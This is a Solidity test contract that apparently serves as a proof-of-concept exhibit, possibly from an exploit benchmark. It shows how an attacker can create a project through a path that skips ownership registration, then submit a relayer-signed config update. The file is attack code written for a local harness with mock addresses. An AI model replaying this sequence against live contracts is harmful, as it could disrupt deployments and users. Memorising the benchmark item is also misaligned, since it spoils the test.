// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L01_r1 is ExhibitHarness {
    address constant LEGIT = address(0xCAFE);
    address constant RELAYER = address(0xBEEF);
    uint256 constant ATTACKER_PK = 0xA11CE;
    address attacker;

    function exploit() internal override {
        attacker = vm.addr(ATTACKER_PK);
        _attacker(attacker);
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Before probe: legit user creates via createAgentWithToken (sets deploymentOwners)
        bytes32 pid1 = keccak256("pid1");
        bytes32 rid1 = _createAgentWithToken(LEGIT, pid1);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid1, rid1);
        bool okBefore = _probeUpdate(LEGIT, pid1, rid1, "cfg1");
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker creates directly via createProjectIDAndDeploymentRequest (deploymentOwners unset)
        bytes32 pid2 = keccak256("pid2");
        vm.prank(attacker);
        bytes32 rid2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "server2");
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // After probe: signed update by attacker via relayer must revert
        bool okAfter = _probeUpdateWithSig(pid2, rid2, "cfg2");
        assertFalse(okAfter, "after probe should revert");
    }

    function _createAgentWithToken(address user, bytes32 pid) internal returns (bytes32 rid) {
        vm.prank(user);
        rid = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }

    function _probeUpdate(address user, bytes32 pid, bytes32 rid, string memory cfg) internal returns (bool ok) {
        vm.prank(user);
        ok = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pid, rid, cfg)
        );
    }

    function _probeUpdateWithSig(bytes32 pid, bytes32 rid, string memory cfg) internal returns (bool ok) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ATTACKER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(RELAYER);
        ok = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector, address(mockToken), pid, rid, cfg, sig
            )
        );
    }
}
